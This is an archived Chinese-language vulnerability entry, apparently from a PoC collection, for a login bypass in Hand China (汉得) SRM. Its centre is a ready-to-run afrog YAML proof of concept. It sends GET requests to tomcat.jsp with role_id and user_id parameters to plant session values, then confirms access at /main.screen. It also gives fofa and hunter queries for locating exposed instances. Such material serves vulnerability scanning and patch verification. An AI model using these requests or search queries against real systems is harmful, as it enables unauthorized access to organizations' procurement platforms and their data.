---
title: 'hand-china-srm-tomcat-jsp-login-bypass: 汉得 SRM tomcat.jsp 登录绕过漏洞'
cve: ''
severity: 高危
type: ''
vendor: apache
product: 汉得SRM Tomcat JSP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hand-china-srm-tomcat-jsp-login-bypass.yaml
biupoc_url: https://poc.biu.life/ti/js8BaeF-m9a2c8Nj_Ih6bXyzS2YR-YF8TXeB37kxfgaJyL64vYiM7PADvr3lor__DiR0r0luM0OyUWOUrdW3RDA9jcFusCanp3-ra9Rj0aEyof4jXIi1jHMzwDEWYbvAXwVzss8
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%B1%89%E5%BE%97SRM%20tomcat.jsp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/Jackhou666666/article/details/133345566
- https://peiqi.wgpsec.org/wiki/webapp/%E6%B1%89%E5%BE%97/%E6%B1%89%E5%BE%97SRM%20tomcat.jsp%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/vuldb/detail/2ce52b23-1289-49ae-841e-f02172005506
- https://avd.aliyun.com/detail?id=AVD-2023-1678195
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/webapp/%E6%B1%89%E5%BE%97SRM-tomcat.jsp-%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://jiwo.org/ken/detail.php?id=3327
- https://zone.ci/aliyun/ali_nonvd/242843.html
- https://gitee.com/hxyue/POC1/blob/main/%E6%B1%89%E5%BE%97SRM%20tomcat.jsp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.moonsec.com/8595.html
---

# hand-china-srm-tomcat-jsp-login-bypass: 汉得 SRM tomcat.jsp 登录绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/js8BaeF-m9a2c8Nj_Ih6bXyzS2YR-YF8TXeB37kxfgaJyL64vYiM7PADvr3lor__DiR0r0luM0OyUWOUrdW3RDA9jcFusCanp3-ra9Rj0aEyof4jXIi1jHMzwDEWYbvAXwVzss8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：汉得SRM Tomcat JSP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: 汉得SRM云平台hunter: web.body="汉得SRM"

## PoC

```yaml
id: hand-china-srm-tomcat-jsp-login-bypass

info:
  name: 汉得 SRM tomcat.jsp 登录绕过漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: 汉得SRM云平台
    hunter: web.body="汉得SRM"
  tags: hand-china,bypass,login
  created: 2023/09/02

rules:
  r0:
    request:
      method: GET
      path: /tomcat.jsp?dataName=role_id&dataValue=1
    expression: response.status == 200 && response.body.bcontains(b'Server Info:') && response.body.bcontains(b'SRM SERVER Info.')
  r1:
    request:
      method: GET
      path: /tomcat.jsp?dataName=user_id&dataValue=1
    expression: response.status == 200 && response.body.bcontains(b'Server Info:') && response.body.bcontains(b'SRM SERVER Info.')
  r2:
    request:
      method: GET
      path: /main.screen
      follow_redirects: true
    expression: response.status == 200
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_hand-china-srm-tomcat-jsp-login-bypass-汉得-srm-tomcat-jsp-登录绕过漏洞.yaml`](../../pocs/2025/2025_hand-china-srm-tomcat-jsp-login-bypass-汉得-srm-tomcat-jsp-登录绕过漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hand-china-srm-tomcat-jsp-login-bypass.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/%E6%B1%89%E5%BE%97SRM%20tomcat.jsp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/Jackhou666666/article/details/133345566
- https://peiqi.wgpsec.org/wiki/webapp/%E6%B1%89%E5%BE%97/%E6%B1%89%E5%BE%97SRM%20tomcat.jsp%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/vuldb/detail/2ce52b23-1289-49ae-841e-f02172005506
- https://avd.aliyun.com/detail?id=AVD-2023-1678195
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/webapp/%E6%B1%89%E5%BE%97SRM-tomcat.jsp-%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://jiwo.org/ken/detail.php?id=3327
- https://zone.ci/aliyun/ali_nonvd/242843.html
- https://gitee.com/hxyue/POC1/blob/main/%E6%B1%89%E5%BE%97SRM%20tomcat.jsp%20%E7%99%BB%E5%BD%95%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.moonsec.com/8595.html
